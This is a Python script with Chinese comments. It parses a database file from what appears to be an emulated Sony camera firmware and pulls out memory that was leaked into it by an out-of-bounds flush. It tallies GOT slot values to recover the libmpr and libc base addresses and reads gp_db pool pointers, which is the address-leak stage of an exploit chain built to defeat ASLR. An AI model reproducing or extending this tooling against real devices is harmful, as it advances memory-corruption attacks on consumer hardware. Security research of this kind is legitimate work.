#!/usr/bin/env python3
"""SIDB flush 泄露解析器 — 从 DATABASE.BIN 的 16KiB 块提取 libmpr/libc/pool 基址

用法: python3 parse_leak.py <DATABASE.BIN> [--delta 0x61de8000]

块1 (probe v4, binary 槽): libmpr [0x42C000,0x430000) = .got.plt 尾
  - lazy 桩: 值 = libmpr_base + 0x8c860+16i → 反算 libmpr_base
  - 已解析: 值 = libc_base + sym_offset → 反算 libc_base
块2 (probe v5, array 槽): libmpr [0x504000,0x508000) = gp_db/gp_onmem 指针
  - gp_db[1] = 真实媒体池基址 → DELTA = libmpr_base - pool
"""
import struct, sys, bisect
from elftools.elf.elffile import ELFFile

LIBMPR = '/home/choco/Downloads/20261009sony7c2/final/a7m5-qemu/runtime/original-usr/lib/libmpr.so'
LIBC   = "/home/choco/Downloads/20261009sony7c2/final/a7m5-qemu/runtime/prepared/root/lib/aarch64-linux-gnu/libc.so.6"
DELTA_GUESS = 0x61de8000

def load_got_syms():
    elf = ELFFile(open(LIBMPR,'rb'))
    rela = elf.get_section_by_name('.rela.plt'); dyn = elf.get_section_by_name('.dynsym')
    m = {}
    for i, r in enumerate(rela.iter_relocations()):
        m[0x428fe8+0x18+8*i] = dyn.get_symbol(r['r_info_sym']).name
    return m

def load_libc_offsets():
    elf = ELFFile(open(LIBC,'rb'))
    dyn = elf.get_section_by_name('.dynsym')
    offs = {}
    for s in dyn.iter_symbols():
        if s['st_value'] and s.name and s.name not in offs:
            offs[s.name] = s['st_value']
    return offs

def main():
    path = sys.argv[1]
    delta = int(sys.argv[sys.argv.index('--delta')+1], 0) if '--delta' in sys.argv else DELTA_GUESS
    got = load_got_syms(); libc = load_libc_offsets()
    f = open(path,'rb'); f.seek(0,2); fsize=f.tell()
    print(f'文件 {fsize} ({fsize/1e9:.2f}GB)')

    # 块1: libmpr [0x42C000, 0x430000) → 文件 [0x42C000+delta, +0x4000)
    b1_off = 0x42C000 + delta
    if b1_off+0x4000 <= fsize:
        f.seek(b1_off); blk = f.read(0x4000)
        # 统计每槽的值
        lazy_votes = {}; libc_votes = {}
        for i in range(0, len(blk)-8, 8):
            addr = 0x42C000 + i          # libmpr GOT 槽地址
            if addr not in got: continue
            V = struct.unpack('<Q', blk[i:i+8])[0]
            if V == 0: continue
            # kimi 核查修正: 未解析槽初值全部 = PLT0 (0x8c840) → libmpr_base = V - 0x8c840
            lb = V - 0x8c840
            lazy_votes[lb] = lazy_votes.get(lb,0)+1
            nm = got[addr]
            # libc 已解析假设
            ln = nm.split('@')[0]
            if ln in libc:
                cb = V - libc[ln]
                libc_votes[cb] = libc_votes.get(cb,0)+1
        print('\n=== 块1 lazy 桩投票 (top5) ===')
        for lb,c in sorted(lazy_votes.items(), key=lambda x:-x[1])[:5]:
            if 0x1000 < lb < 0x800000000000: print(f'  libmpr_base={lb:#x} 票数={c}')
        print('=== 块1 libc 已解析投票 (top5) ===')
        for cb,c in sorted(libc_votes.items(), key=lambda x:-x[1])[:5]:
            if 0x1000 < cb < 0x800000000000: print(f'  libc_base={cb:#x} 票数={c}')
    else:
        print(f'块1 超出文件范围 ({b1_off:#x} > {fsize:#x}) — flush 未发生或 delta 不对')

    # 块2: gp_db
    b2_off = 0x506040 + delta
    if b2_off+40 <= fsize:
        f.seek(b2_off); pdb = f.read(40)
        print('\n=== gp_db (5 槽) ===')
        for i in range(5):
            V = struct.unpack('<Q', pdb[i*8:i*8+8])[0]
            print(f'  gp_db[{i}] = {V:#x}')
    else:
        print(f'\n块2 (gp_db) 超出文件 — v5 才有')

    # 探针标记
    for tag, off in [('PROBE05(binary)', 0x42f25e+delta), ('PROBE05(array)', 0x507418+delta)]:
        if off+9 <= fsize:
            f.seek(off); mk = f.read(9)
            print(f'\n{tag} @{off:#x}: {mk} {"✓" if mk[:1]==b"P" else "?"}')

if __name__ == '__main__':
    main()
